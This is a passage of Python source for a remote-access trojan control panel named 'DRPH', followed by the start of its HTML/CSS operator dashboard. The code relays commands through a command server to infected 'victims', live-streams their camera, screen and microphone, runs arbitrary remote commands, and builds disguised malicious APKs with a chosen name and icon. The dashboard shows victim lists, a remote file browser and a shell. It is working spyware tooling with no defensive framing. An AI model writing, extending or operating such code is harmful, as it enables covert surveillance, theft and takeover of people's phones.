            else: self._send(404, {"err": "no apk"})
        elif self.path.startswith('/api/stream'): self._serve_mjpeg()
        elif self.path.startswith('/api/audio'): self._serve_audio()
        else: self._send(404, {"err": "not found"})

    def _parse_qs(self):
        idx = self.path.find('?'); qs = {}
        if idx < 0: return qs
        for kv in self.path[idx + 1:].split('&'):
            p = kv.split('=', 2)
            if len(p) == 2:
                try: qs[urllib.parse.unquote(p[0])] = urllib.parse.unquote(p[1])
                except Exception: pass
        return qs

    def _serve_mjpeg(self):
        qs = self._parse_qs()
        victim = qs.get('victim', '').strip()
        cam = qs.get('cam', '0').strip()
        batch = int(qs.get('batch', '60'))
        fps = float(qs.get('fps', '25'))
        server, admin = self._session()
        if not victim or not server or not admin:
            self._send(400, {"err": "victim or session missing"}); return
        try:
            self.send_response(200)
            self.send_header('Content-Type', 'multipart/x-mixed-replace; boundary=frame')
            self.send_header('Cache-Control', 'no-store, no-cache, must-revalidate')
            self.send_header('Pragma', 'no-cache')
            self.send_header('Connection', 'close')
            self.end_headers()
            self.close_connection = True
        except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): return
        delay = 1.0 / max(1.0, fps)
        stop_evt = threading.Event()
        fq = queue.Queue(maxsize=6)
        pace = {"dt": 0.4}

        def fetcher():
            since_ts = 0
            start_errs = 0
            while not stop_evt.is_set():
                t0 = time.monotonic()
                try:
                    cmd_prefix = '__screenbatch__' if cam == 'screen' else '__cambatch__'
                    if cam == 'screen':
                        cmd = f'{cmd_prefix} {batch} {since_ts}' if since_ts > 0 else f'{cmd_prefix} {batch}'
                    else:
                        cmd = f'{cmd_prefix} {batch} {cam} {since_ts}' if since_ts > 0 else f'{cmd_prefix} {batch} {cam}'
                    r = _proxy_cmd(server, admin, victim, cmd, timeout=25)
                    u = _unwrap(r)
                    out = u.get('out') or ''
                    if out.startswith('__FRAMEBATCH2__:'):
                        _, _, rest = out.partition(':')
                        ts_s, _, rest = rest.partition(':')
                        _, _, frames_str = rest.partition(':')
                        try: since_ts = int(ts_s)
                        except Exception: pass
                    elif out.startswith('__FRAMEBATCH__:'):
                        _, _, body = out.partition(':')
                        _, _, frames_str = body.partition(':')
                    else:
                        if out.startswith('ERR starting'):
                            start_errs += 1
                            if start_errs >= 6:
                                break
                        time.sleep(0.15)
                        continue
                    start_errs = 0
                    jpegs = []
                    for fb64 in frames_str.split('|'):
                        if not fb64: continue
                        try: jpegs.append(base64.b64decode(fb64))
                        except Exception: pass
                    if jpegs:
                        dt = time.monotonic() - t0
                        pace["dt"] = pace["dt"] * 0.65 + dt * 0.35
                        while not stop_evt.is_set():
                            try:
                                fq.put(jpegs, timeout=0.5)
                                break
                            except queue.Full:
                                continue
                except Exception:
                    time.sleep(0.2)
            try: fq.put(None, timeout=0.5)
            except Exception: pass

        threading.Thread(target=fetcher, daemon=True).start()
        try:
            # Brief pre-buffer (up to 0.35s) for smooth live playback without noticeable lag
            first = fq.get()
            if first is None:
                return
            pre_deadline = time.monotonic() + 0.35
            while fq.empty() and time.monotonic() < pre_deadline:
                time.sleep(0.02)
            smooth_step = max(delay, min(0.06, pace["dt"] / max(1, len(first))))
            next_t = time.perf_counter()
            pending = first
            while pending is not None:
                n = max(1, len(pending))
                qlen = fq.qsize()
                base_step = max(delay, pace["dt"] / n)
                if qlen == 0:
                    target_step = min(0.10, base_step * 1.08)
                elif qlen >= 3:
                    target_step = max(delay, base_step * 0.80)
                else:
                    target_step = base_step
                smooth_step = smooth_step * 0.85 + target_step * 0.15
                for jpeg in pending:
                    hdr = b'--frame\r\nContent-Type: image/jpeg\r\nContent-Length: ' + str(len(jpeg)).encode() + b'\r\n\r\n'
                    self.wfile.write(hdr + jpeg + b'\r\n')
                    self.wfile.flush()
                    next_t += smooth_step
                    rem = next_t - time.perf_counter()
                    if rem > 0:
                        time.sleep(rem)
                    elif rem < -0.25:
                        next_t = time.perf_counter()
                pending = fq.get()
        except (BrokenPipeError, ConnectionAbortedError, ConnectionResetError):
            return
        finally:
            stop_evt.set()

    def _serve_audio(self):
        qs = self._parse_qs()
        victim = qs.get('victim', '').strip()
        chunk_ms = int(qs.get('chunk', '1000'))
        server, admin = self._session()
        if not victim or not server or not admin:
            self._send(400, {"err": "victim or session missing"}); return
        try:
            self.send_response(200)
            self.send_header('Content-Type', 'audio/wav')
            self.send_header('Cache-Control', 'no-store')
            self.send_header('Connection', 'close')
            self.end_headers()
            self.close_connection = True
        except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): return
        first = True
        failures = 0
        max_failures = 6
        cmd = f'__audiochunk__ {chunk_ms}'
        while True:
            try:
                r = _proxy_cmd(server, admin, victim, cmd, timeout=20)
                u = _unwrap(r)
                out = u.get('out') or ''
                if not out.startswith('__WAV__:'):
                    failures += 1
                    if failures >= max_failures: return
                    time.sleep(0.25); continue
                failures = 0
                _, _, b64 = out.partition(':')
                _, _, b64 = b64.partition(':')
                try: wav = base64.b64decode(b64)
                except Exception: continue
                if not first and len(wav) > 44: wav = wav[44:]
                first = False
                self.wfile.write(wav); self.wfile.flush()
            except (BrokenPipeError, ConnectionAbortedError, ConnectionResetError): return
            except Exception:
                failures += 1
                if failures >= max_failures: return
                try: time.sleep(0.3)
                except Exception: return

    def do_POST(self):
        try:
            length = int(self.headers.get('Content-Length', 0))
            body = json.loads(self.rfile.read(length).decode())
            if self.path == '/api/session':
                with SESSION["lock"]:
                    SESSION["server"] = body.get('server')
                    SESSION["admin"] = body.get('admin')
                self._send(200, {"ok": True})
            elif self.path == '/api/victims':
                try:
                    url = body['server'] + '/admin/victims'
                    with _remote(url, headers={'X-DRPH-Admin': body['admin']}, timeout=15) as r: raw = r.read()
                    self._send(200, json.loads(raw))
                except Exception as e: self._send(500, {"err": str(e)})
            elif self.path == '/api/cmd':
                try:
                    res = _proxy_cmd(body['server'], body['admin'], body['vid'], body['cmd'], timeout=60)
                    self._send(200, res)
                except Exception as e: self._send(200, {"err": str(e)})
            elif self.path == '/api/build':
                with _BUILD_LOCK:
                    if BUILD_STATUS["state"] == "building":
                        self._send(400, {"err": "already building"}); return
                    BUILD_STATUS["state"] = "building"; BUILD_STATUS["log"] = []; BUILD_STATUS["apk"] = None
                def log_cb(msg):
                    with _BUILD_LOCK: BUILD_STATUS["log"].append(msg)
                def work():
                    icon_path = None
                    try:
                        if body.get('icon_b64'):
                            icon_path = os.path.abspath("temp_icon.png")
                            with open(icon_path, "wb") as f: f.write(base64.b64decode(body['icon_b64']))
                        pad_mb = float(body.get('pad_mb') or 0)
                        ok, res = build_apk(body['url'], body['token'], body['app_name'], icon_path, "web_build", pad_mb, log_cb)
                        with _BUILD_LOCK:
                            if ok: BUILD_STATUS["state"] = "done"; BUILD_STATUS["apk"] = res
                            else: BUILD_STATUS["state"] = "error"
                        if not ok: log_cb(f"Build failed: {res}")
                    except Exception as e:
                        import traceback
                        log_cb("Exception: " + str(e)); log_cb(traceback.format_exc())
                        with _BUILD_LOCK: BUILD_STATUS["state"] = "error"
                    finally:
                        if icon_path and os.path.isfile(icon_path):
                            try: os.remove(icon_path)
                            except Exception: pass
                threading.Thread(target=work, daemon=True).start()
                self._send(200, {"ok": True})
            else: self._send(404, {"err": "not found"})
        except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): self.close_connection = True
    def log_message(self, format, *args): pass

# ============================================================
# HTML
# ============================================================
HTML = r'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>DRPH</title>
<style>
:root{
  --bg:#050507;--panel:#0b0b0e;--panel2:#121217;--bd:#1c1c24;--bd2:#2a2a36;
  --tx:#f4f4f5;--txm:#a1a1aa;--txd:#71717a;--txu:#52525b;
  --ac:#f4f4f5;--gr:#10b981;--rd:#f43f5e;--am:#fbbf24;--cy:#22d3ee;
  --r:8px;--rs:6px;
}
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
html,body{height:100%;background:var(--bg);color:var(--tx);
  background-image:radial-gradient(rgba(255,255,255,0.04) 1px, transparent 1px);
  background-size:24px 24px;
  font-family:ui-monospace,SFMono-Regular,"JetBrains Mono","Fira Code",Consolas,monospace;
  font-size:12.5px;-webkit-font-smoothing:antialiased;overflow:hidden}
body{display:flex;flex-direction:column}
button{background:var(--ac);color:#09090b;border:1px solid rgba(255,255,255,0.2);padding:7px 14px;
  border-radius:var(--rs);font-family:inherit;font-size:12px;font-weight:600;
  cursor:pointer;transition:all .14s;min-height:32px}
button:hover{filter:brightness(1.08);box-shadow:0 0 14px rgba(255,255,255,0.16)}
button:disabled{opacity:.35;cursor:not-allowed;box-shadow:none}
button.ghost{background:rgba(18,18,23,0.8);color:var(--txm);border:1px solid var(--bd2)}
button.ghost:hover{background:var(--panel2);color:var(--tx);border-color:rgba(255,255,255,0.28);box-shadow:none}
button.sm{padding:5px 10px;font-size:11px;min-height:28px}
button.danger{background:var(--rd);color:#fff1f2;border-color:rgba(244,63,94,0.5)}
button.gr{background:var(--gr);color:#02140c}
input,select{background:#09090c;border:1px solid var(--bd2);color:var(--tx);
  padding:7px 10px;border-radius:var(--rs);font-family:inherit;font-size:12px;outline:none;min-height:32px}
input:focus,select:focus{border-color:var(--cy);box-shadow:0 0 0 2px rgba(34,211,238,0.15)}
input[type=range]{padding:0;min-height:auto;accent-color:var(--cy);border:none;background:transparent;cursor:pointer}

.topbar{display:flex;align-items:center;justify-content:space-between;
  padding:8px 14px;min-height:50px;border-bottom:1px solid var(--bd2);flex-shrink:0;
  background:linear-gradient(180deg,#0e0e12 0%,#070709 100%);gap:10px;flex-wrap:wrap}
.brand{display:flex;align-items:baseline;gap:8px;flex-shrink:0}
.brand .name{font-weight:700;font-size:15px;color:var(--tx);letter-spacing:.08em;text-shadow:0 0 12px rgba(255,255,255,0.22)}
.brand .ver{font-size:10.5px;color:var(--cy);font-family:ui-monospace,monospace}
.conn{display:flex;align-items:center;gap:6px;flex:1;max-width:640px;min-width:220px}
.conn input.url{flex:1;font-family:ui-monospace,monospace;min-width:0}
.conn input.token{width:104px;font-family:ui-monospace,monospace}
.mob-nav{display:none;border-bottom:1px solid var(--bd2);background:#090e14;padding:4px 8px;gap:6px;flex-shrink:0}
.mob-nav button{flex:1;background:transparent;color:var(--txd);border:1px solid transparent;font-size:11px;padding:6px 8px}
.mob-nav button.active{background:var(--panel2);color:var(--gr);border-color:var(--bd2)}
.status-pill{display:flex;align-items:center;gap:6px;padding:5px 10px;
  border-radius:16px;background:var(--panel);border:1px solid var(--bd);
  font-size:11px;color:var(--txm);font-weight:500;flex-shrink:0;font-family:ui-monospace,monospace}
.status-pill .dot{width:7px;height:7px;border-radius:50%;background:var(--txu);transition:all .3s}
.status-pill.connected .dot{background:var(--gr);box-shadow:0 0 8px var(--gr);animation:pulse 2s infinite}
.status-pill.connected{color:var(--gr);border-color:#166534}
.status-pill.old .dot{background:var(--rd);box-shadow:0 0 8px var(--rd)}
.status-pill.old{color:var(--rd);border-color:#7f1d1d}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.45}}

.main{flex:1;display:flex;overflow:hidden;min-height:0}
.rail{display:flex;flex-direction:column;min-height:0;flex-shrink:0;background:#0b0b0d}
.rail-victims{width:260px;border-right:1px solid var(--bd)}
.rail-files{width:340px;border-right:1px solid var(--bd)}
.rail .scroll{overflow-y:auto;flex:1;min-height:0}
.scroll::-webkit-scrollbar{width:8px}
.scroll::-webkit-scrollbar-thumb{background:var(--panel2);border-radius:4px}
.section-label{font-size:10px;font-weight:600;color:var(--txu);text-transform:uppercase;
  letter-spacing:.08em;padding:14px 14px 8px;display:flex;align-items:center;
  justify-content:space-between;flex-wrap:wrap;gap:6px}
.section-label .count{color:var(--txd);font-weight:500;margin-left:4px}
.section-label .actions{display:flex;gap:2px;flex-wrap:wrap}
.section-label .actions button{background:transparent;color:var(--txd);border:none;
  padding:2px 6px;font-size:11px;border-radius:4px;cursor:pointer;font-weight:500}
.section-label .actions button:hover{background:var(--panel);color:var(--tx)}

.victims{padding:0 6px 10px}
.victim{display:flex;align-items:center;gap:10px;padding:8px 10px;
  border-radius:var(--rs);cursor:pointer;font-size:12px;border:1px solid transparent;transition:all .12s}
.victim:hover{background:var(--panel)}
.victim.selected{background:var(--panel2);border-color:var(--bd2)}
.victim .v-dot{width:8px;height:8px;border-radius:50%;flex-shrink:0;background:var(--txu)}
.victim.online .v-dot{background:var(--gr);box-shadow:0 0 8px var(--gr)}
.victim.idle .v-dot{background:var(--am);box-shadow:0 0 6px var(--am)}
.victim .v-body{flex:1;min-width:0}
.victim .v-host{font-weight:600;color:var(--tx);font-size:12px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.victim .v-sub{color:var(--txd);font-size:11px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;margin-top:1px}
.victim .v-age{color:var(--txu);font-size:10px;font-family:ui-monospace,monospace;white-space:nowrap}

.files-banner{background:#3b1818;color:#fca5a5;font-size:11px;padding:8px 12px;
  border-bottom:1px solid #7f1d1d;line-height:1.5;display:none}
.files-banner.show{display:block}
.files-banner code{background:rgba(0,0,0,.4);padding:1px 4px;border-radius:3px;font-family:ui-monospace,monospace}

.path-bar{display:flex;gap:4px;padding:8px 10px;border-bottom:1px solid var(--bd)}
.path-bar input{flex:1;font-family:ui-monospace,monospace;font-size:11px;padding:5px 9px;min-width:0}
.path-bar button{padding:5px 9px;background:var(--panel);color:var(--txm);border:1px solid var(--bd);font-size:12px;flex-shrink:0}
.shortcut-row{display:flex;gap:3px;padding:0 10px 8px;flex-wrap:wrap}
.shortcut-row button{padding:3px 8px;background:var(--panel);color:var(--txd);border:1px solid var(--bd);
  font-size:10px;font-family:ui-monospace,monospace;border-radius:10px;font-weight:500}
.shortcut-row button:hover{background:var(--panel2);color:var(--tx)}
.files{padding:6px 6px 10px}
.file-row{display:flex;align-items:center;gap:8px;padding:5px 10px;
  border-radius:var(--rs);cursor:pointer;font-size:12px;font-family:ui-monospace,monospace;
  color:var(--txm);position:relative}
.file-row:hover{background:var(--panel);color:var(--tx)}
.file-row .f-icon{width:16px;text-align:center;color:var(--txu);font-size:12px;flex-shrink:0}
.file-row.dir .f-icon{color:var(--am)}
.file-row.dir .f-name{color:var(--tx)}
.file-row.apk .f-icon{color:var(--gr)}
.file-row.media .f-icon{color:var(--cy)}
.file-row .f-name{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.file-row .f-size{color:var(--txu);font-size:11px}
.file-row .f-actions{display:none;gap:1px;margin-left:4px}
.file-row:hover .f-actions{display:flex}
.file-row .fa{background:transparent;border:none;color:var(--txd);
  padding:2px 5px;border-radius:4px;font-size:11px;line-height:1;cursor:pointer;font-weight:600;font-family:inherit}
.file-row .fa:hover{background:var(--bd);color:var(--tx)}
.file-row .fa.del:hover{color:var(--rd)}
.file-row .fa.inst:hover{color:var(--gr)}
.file-row .fa.view:hover{color:var(--cy)}
.file-row .fa.ren:hover{color:var(--am)}
.empty-hint{color:var(--txu);font-size:11px;padding:16px;text-align:center;
  font-style:italic;white-space:pre-wrap;word-break:break-word}
.empty-hint pre{margin-top:8px;text-align:left;background:var(--panel);border:1px solid var(--bd);
  border-radius:var(--rs);padding:8px;font-size:10px;line-height:1.4;color:var(--txd);
  max-height:300px;overflow:auto;font-style:normal}

.content{flex:1;display:flex;flex-direction:column;min-width:0;min-height:0}
.tabs{display:flex;padding:0 16px;height:44px;align-items:stretch;
  border-bottom:1px solid var(--bd);flex-shrink:0;background:#0b0b0d}
.tab{padding:0 14px;display:flex;align-items:center;color:var(--txd);
  font-size:12px;font-weight:500;cursor:pointer;border-bottom:2px solid transparent;
  margin-bottom:-1px;gap:6px;background:transparent;border-top:0;border-left:0;border-right:0}
.tab:hover{color:var(--txm)}
.tab.active{color:var(--tx);border-bottom-color:var(--tx)}
.tab-pane{flex:1;min-height:0;display:none;flex-direction:column;padding:14px;gap:12px;overflow-y:auto}
.tab-pane.active{display:flex}
.ctl-card{background:var(--panel);border:1px solid var(--bd2);border-radius:var(--r);padding:12px;display:flex;flex-direction:column;gap:8px}
.ctl-readout{font-size:11px;color:var(--cy);background:#070b10;border:1px solid var(--bd);border-radius:var(--rs);padding:8px 10px;white-space:pre-wrap;word-break:break-word;min-height:30px}
.ctl-readout a{color:var(--gr);text-decoration:underline}
@media (max-width: 900px){
  .mob-nav{display:flex}
  .rail-victims,.rail-files{width:100%;border-right:none}
  .rail-victims,.rail-files,.content{display:none;flex:1;min-height:0}
  body[data-mob="devices"] .rail-victims{display:flex}
  body[data-mob="files"] .rail-files{display:flex}
  body[data-mob="console"] .content{display:flex}
  .cam-dual{flex-direction:column;overflow-y:auto}
  .cam-panel{min-height:220px}
  .topbar{padding:8px 10px}
  .conn{order:3;flex-basis:100%;max-width:none}
}

.ctl-row{display:flex;gap:6px;flex-wrap:wrap;align-items:center}
.ctl-section-hdr{font-size:11px;color:var(--txu);text-transform:uppercase;
  letter-spacing:.08em;font-weight:600;margin-top:4px}

.shell{flex:1;display:flex;flex-direction:column;background:var(--panel);
  border:1px solid var(--bd);border-radius:var(--r);overflow:hidden;min-height:0}
.shell-out{flex:1;overflow-y:auto;padding:14px;font-family:ui-monospace,monospace;
  font-size:12px;line-height:1.6;white-space:pre-wrap;word-break:break-word;color:var(--txm)}
.shell-out .ln{margin:0}
.shell-out .ln.cmd{color:var(--tx);font-weight:600}
.shell-out .ln.err{color:var(--rd)}
.shell-out .ln.ok{color:var(--gr)}
.shell-out .ln.pending{color:var(--txd);font-style:italic}
.shell-in{display:flex;flex-direction:column;border-top:1px solid var(--bd);background:var(--bg);padding:8px 14px 10px}
.shell-in .prompt-top{font-family:ui-monospace,monospace;font-size:12px;line-height:1.4;user-select:none;white-space:pre-wrap;word-break:break-all}
.shell-in .prompt-row{display:flex;align-items:center}
.shell-in .prompt{padding:2px 6px 2px 0;color:var(--txu);
  font-family:ui-monospace,monospace;font-size:12px;user-select:none;white-space:pre}
.shell-in input{flex:1;background:transparent;border:none;outline:none;
  padding:2px 0;color:var(--tx);font-family:ui-monospace,monospace;font-size:12px}
.kali-br{color:#38bdf8}.kali-usr{color:#4ade80;font-weight:600}.kali-usr.root{color:#f87171}.kali-path{color:#e2e8f0;font-weight:600}.kali-sym{color:#38bdf8;font-weight:700}.kali-sym.root{color:#f87171}

.cam-controls{display:flex;flex-wrap:wrap;gap:6px;align-items:center}
.cam-controls .group{display:flex;align-items:center;gap:6px;background:var(--panel);
  border:1px solid var(--bd);padding:4px 10px;border-radius:var(--rs);font-size:11px;color:var(--txm)}
.cam-controls .group input[type=number]{width:70px;font-family:ui-monospace,monospace}
.cam-controls .group select{font-family:ui-monospace,monospace;font-size:11px;padding:4px 6px}
.cam-dual{flex:1;display:flex;gap:12px;min-height:0}
.cam-panel{flex:1;display:flex;flex-direction:column;min-width:0;background:var(--panel);
  border:1px solid var(--bd);border-radius:var(--r);overflow:hidden}
.cam-panel-hdr{padding:10px 14px;border-bottom:1px solid var(--bd);font-size:11px;
  font-weight:600;text-transform:uppercase;letter-spacing:.08em;color:var(--txm);
  display:flex;align-items:center;justify-content:space-between;gap:8px}
.cam-panel-hdr .st{font-family:ui-monospace,monospace;font-size:10px;color:var(--txd);
  font-weight:500;text-transform:none;letter-spacing:0}
.cam-panel-hdr .st.live{color:var(--gr)}
.cam-panel-hdr .st.warn{color:var(--am)}
.cam-panel-hdr .st.err{color:var(--rd)}
.cam-view{flex:1;background:#000;display:flex;align-items:center;justify-content:center;
  overflow:hidden;position:relative;min-height:0}
.cam-view img{max-width:100%;max-height:100%;object-fit:contain;display:none}
.cam-view img.active{display:block}
.cam-view .warm{color:var(--txd);font-family:ui-monospace,monospace;font-size:11px;text-align:center;padding:20px;z-index:2;position:absolute;background:rgba(0,0,0,.55);border-radius:6px}
.cam-view img.active + .warm{display:none}
.cam-panel-hdr .cam-hdr-r{display:flex;align-items:center;gap:6px}
.cam-fs-btn{background:transparent;border:1px solid var(--bd);color:var(--txm);border-radius:4px;padding:2px 7px;font-size:10px;cursor:pointer}
.cam-fs-btn:hover{border-color:var(--cy,#22d3ee);color:var(--tx)}
.cam-screen-bar{display:flex;flex-wrap:wrap;gap:5px;padding:6px 10px;border-top:1px solid var(--bd);background:rgba(0,0,0,.25);align-items:center}
#cam-fs{position:fixed;inset:0;background:#050507;display:none;flex-direction:column;z-index:1050}
#cam-fs.show{display:flex}
#cam-fs .fs-top{display:flex;align-items:center;justify-content:space-between;gap:10px;padding:10px 16px;background:rgba(12,12,16,.92);border-bottom:1px solid var(--bd);z-index:3}
#cam-fs .fs-title{font-family:ui-monospace,monospace;font-size:12px;font-weight:600;letter-spacing:.08em;text-transform:uppercase;color:var(--tx)}
#cam-fs .fs-stage{flex:1;position:relative;display:flex;align-items:center;justify-content:center;overflow:hidden;background:#000;min-height:0}
#cam-fs-img{max-width:100%;max-height:100%;object-fit:contain;user-select:none;-webkit-user-drag:none}
#cam-fs-img.touch-on,#camscreen-img.touch-on{cursor:crosshair}
#cam-fs .fs-bot{display:none;flex-wrap:wrap;align-items:center;justify-content:center;gap:6px;padding:10px 14px;background:rgba(12,12,16,.94);border-top:1px solid var(--bd);z-index:3}
#cam-fs.is-screen .fs-bot{display:flex}
#cam-fs-apps{position:absolute;right:12px;bottom:64px;width:min(340px,90vw);max-height:60vh;background:rgba(16,16,22,.97);border:1px solid var(--bd);border-radius:var(--r);display:none;flex-direction:column;z-index:5;overflow:hidden;box-shadow:0 12px 40px rgba(0,0,0,.7)}
#cam-fs-apps.show{display:flex}
.touch-ripple{position:fixed;width:22px;height:22px;border-radius:50%;border:2px solid #22d3ee;background:rgba(34,211,238,.25);pointer-events:none;transform:translate(-50%,-50%) scale(.4);opacity:1;transition:transform .35s ease,opacity .35s ease;z-index:1100}
.app-list{display:flex;flex-direction:column;gap:4px;max-height:260px;overflow-y:auto;padding-right:2px}
.app-row{display:flex;align-items:center;justify-content:space-between;gap:8px;padding:6px 10px;background:rgba(255,255,255,.03);border:1px solid var(--bd);border-radius:6px;font-size:12px}
.app-row .app-meta{min-width:0;flex:1}
.app-row .app-nm{font-weight:600;color:var(--tx);white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.app-row .app-pkg{font-family:ui-monospace,monospace;font-size:10px;color:var(--txd);white-space:nowrap;overflow:hidden;text-overflow:ellipsis}

.graph-wrap{flex:1;display:flex;flex-direction:column;gap:10px;min-height:0}
.graph-canvas-wrap{flex:1;position:relative;
  background:radial-gradient(ellipse at 50% 40%, #14141a 0%, #0a0a0d 55%, #060608 100%);
  border:1px solid var(--bd);border-radius:var(--r);overflow:hidden;min-height:280px}
#net-graph{display:block;width:100%;height:100%;cursor:default}
.graph-meta{display:flex;gap:8px;flex-wrap:wrap;padding:10px 14px;background:var(--panel);
  border:1px solid var(--bd);border-radius:var(--r);font-size:11px;color:var(--txm);
  font-family:ui-monospace,monospace;align-items:center}
.graph-meta .kv{display:flex;gap:6px;align-items:center}
.graph-meta .kv .k{color:var(--txu)}
.graph-meta .kv .v{color:var(--tx)}
.graph-meta .kv .v.online{color:var(--gr)}
.graph-meta .kv .v.idle{color:var(--am)}
.graph-meta .kv .v.offline{color:var(--txu)}
.graph-meta .sep{color:var(--txu)}

#viewer{position:fixed;inset:0;background:rgba(0,0,0,.92);display:none;
  align-items:center;justify-content:center;z-index:1000;flex-direction:column}
#viewer.show{display:flex}
#viewer .bar{position:absolute;top:0;left:0;right:0;padding:12px 16px;display:flex;
  align-items:center;justify-content:space-between;
  background:linear-gradient(180deg,rgba(0,0,0,.9),transparent);gap:12px;z-index:2}
#viewer .bar .nm{font-family:ui-monospace,monospace;font-size:12px;color:var(--tx);
  overflow:hidden;text-overflow:ellipsis;white-space:nowrap;flex:1}
#viewer .bar .idx{font-family:ui-monospace,monospace;font-size:11px;color:var(--txm);flex-shrink:0}
#viewer .bar button{background:rgba(255,255,255,.1);color:var(--tx);border:1px solid rgba(255,255,255,.15)}
#viewer .body{flex:1;display:flex;align-items:center;justify-content:center;padding:64px 24px;min-height:0;width:100%}
#viewer .body img,#viewer .body video,#viewer .body audio{max-width:100%;max-height:100%;border-radius:var(--rs)}
#viewer .body audio{width:60%}
#viewer .vh{color:var(--txm);font-family:ui-monospace,monospace;font-size:12px;text-align:center;padding:32px}
#viewer .vh.err{color:var(--rd)}
#viewer .nav{position:absolute;top:50%;transform:translateY(-50%);background:rgba(0,0,0,.6);
  border:1px solid rgba(255,255,255,.15);color:#fff;width:48px;height:48px;border-radius:50%;
  font-size:20px;cursor:pointer;display:flex;align-items:center;justify-content:center;z-index:2}
#viewer .nav:hover{background:rgba(0,0,0,.85)}
#viewer .nav.prev{left:16px}
#viewer .nav.next{right:16px}
#viewer .hint{position:absolute;bottom:12px;left:50%;transform:translateX(-50%);
  font-family:ui-monospace,monospace;font-size:10px;color:var(--txd);
  background:rgba(0,0,0,.6);padding:4px 10px;border-radius:10px;border:1px solid rgba(255,255,255,.08)}

#build{position:fixed;inset:0;background:rgba(0,0,0,.75);display:none;
  align-items:center;justify-content:center;z-index:900}
#build.show{display:flex}
#build .box{width:640px;max-width:92vw;max-height:86vh;background:var(--panel);
  border:1px solid var(--bd);border-radius:var(--r);display:flex;flex-direction:column;overflow:hidden}
#build .box .hd{padding:14px 18px;border-bottom:1px solid var(--bd);font-weight:600;
  font-size:13px;display:flex;align-items:center;justify-content:space-between}
#build .box .bd{padding:16px 18px;display:flex;flex-direction:column;gap:10px;overflow-y:auto}
#build .box .bd label{font-size:11px;color:var(--txm);font-weight:500;
  text-transform:uppercase;letter-spacing:.06em}
#build .box .bd input{width:100%}
#build .box .ft{padding:12px 18px;border-top:1px solid var(--bd);display:flex;
  gap:8px;justify-content:flex-end}
#build .log{padding:10px 18px;border-top:1px solid var(--bd);max-height:200px;overflow-y:auto;
  font-family:ui-monospace,monospace;font-size:11px;color:var(--txd);
  white-space:pre-wrap;line-height:1.5}
#build .warn{padding:10px 18px;background:#3b2a18;color:#fcd34d;font-size:11px;line-height:1.5;border-bottom:1px solid #7f6320}

.toast{position:fixed;bottom:24px;left:50%;transform:translateX(-50%);
  background:var(--panel2);border:1px solid var(--bd2);color:var(--tx);
  padding:10px 18px;border-radius:20px;font-size:12px;z-index:1100;
  box-shadow:0 4px 20px rgba(0,0,0,.5);opacity:0;transition:opacity .2s;pointer-events:none}
.toast.show{opacity:1}

.upbar{position:fixed;bottom:0;left:0;right:0;height:3px;background:transparent;z-index:1150}
.upbar .fill{height:100%;background:linear-gradient(90deg,var(--gr),var(--cy));width:0;transition:width .15s}
#rose-loader{position:fixed;inset:0;z-index:9999;background:radial-gradient(circle at 50% 42%,#240409 0%,#0b0103 48%,#020203 100%);display:flex;flex-direction:column;align-items:center;justify-content:center;gap:18px;transition:opacity .55s ease,visibility .55s ease}
#rose-loader::before{content:"";position:absolute;inset:0;background:radial-gradient(circle at center,transparent 35%,rgba(0,0,0,0.88) 100%);pointer-events:none}
#rose-loader.hide{opacity:0;visibility:hidden;pointer-events:none}
.rose-spin{width:118px;height:138px;position:relative;z-index:1;animation:roseBreathe 2.6s ease-in-out infinite}
@keyframes roseBreathe{0%,100%{transform:scale(1) translateY(0);filter:drop-shadow(0 0 14px rgba(185,28,28,0.65)) drop-shadow(0 0 36px rgba(127,29,29,0.5))}50%{transform:scale(1.06) translateY(-2px);filter:drop-shadow(0 0 24px rgba(220,38,38,0.95)) drop-shadow(0 0 54px rgba(153,27,27,0.75))}}
.rose-drip{transform-origin:center top;animation:bloodDrip 2.4s ease-in infinite}
@keyframes bloodDrip{0%{transform:translateY(0) scaleY(0.8);opacity:.95}70%{transform:translateY(10px) scaleY(1.15);opacity:.85}100%{transform:translateY(18px) scaleY(0.6);opacity:0}}
.rose-label{position:relative;z-index:1;font-size:12px;font-weight:700;letter-spacing:.34em;color:#fca5a5;text-shadow:0 0 14px rgba(220,38,38,0.85),0 0 2px #000;animation:labelFlicker 3.2s infinite}
.rose-sub{position:relative;z-index:1;font-size:10px;letter-spacing:.22em;color:#7f1d1d;text-transform:uppercase}
@keyframes labelFlicker{0%,92%,96%,100%{opacity:1}94%{opacity:.45}98%{opacity:.75}}
.topbar{box-shadow:0 4px 24px rgba(0,0,0,0.65)}
.ctl-card{transition:border-color .18s ease,box-shadow .18s ease}
.ctl-card:hover{border-color:#3a3a4a;box-shadow:0 4px 18px rgba(0,0,0,0.45)}
.tab.active{color:#fff;border-bottom-color:var(--rd);text-shadow:0 0 10px rgba(244,63,94,0.35)}
</style>
</head>
<body>
<div id="rose-loader">
  <svg class="rose-spin" viewBox="0 0 120 140" fill="none" xmlns="http://www.w3.org/2000/svg">
    <defs>
      <radialGradient id="rgOuter" cx="50%" cy="40%" r="60%">
        <stop offset="0%" stop-color="#dc2626"/>
        <stop offset="55%" stop-color="#7f1d1d"/>
        <stop offset="100%" stop-color="#1a0306"/>
      </radialGradient>
      <radialGradient id="rgMid" cx="45%" cy="35%" r="60%">
        <stop offset="0%" stop-color="#ef4444"/>
        <stop offset="55%" stop-color="#991b1b"/>
        <stop offset="100%" stop-color="#2b0409"/>
      </radialGradient>
      <radialGradient id="rgCore" cx="50%" cy="45%" r="55%">
        <stop offset="0%" stop-color="#450a0a"/>
        <stop offset="65%" stop-color="#b91c1c"/>
        <stop offset="100%" stop-color="#0d0103"/>
      </radialGradient>
    </defs>
    <!-- Twisted thorny stem -->
    <path d="M60 76 C57 92 64 106 59 126" stroke="#1f291e" stroke-width="4" stroke-linecap="round"/>
    <path d="M60 76 C57 92 64 106 59 126" stroke="#3f1016" stroke-width="1.5" stroke-linecap="round"/>
    <!-- Sharp thorns -->
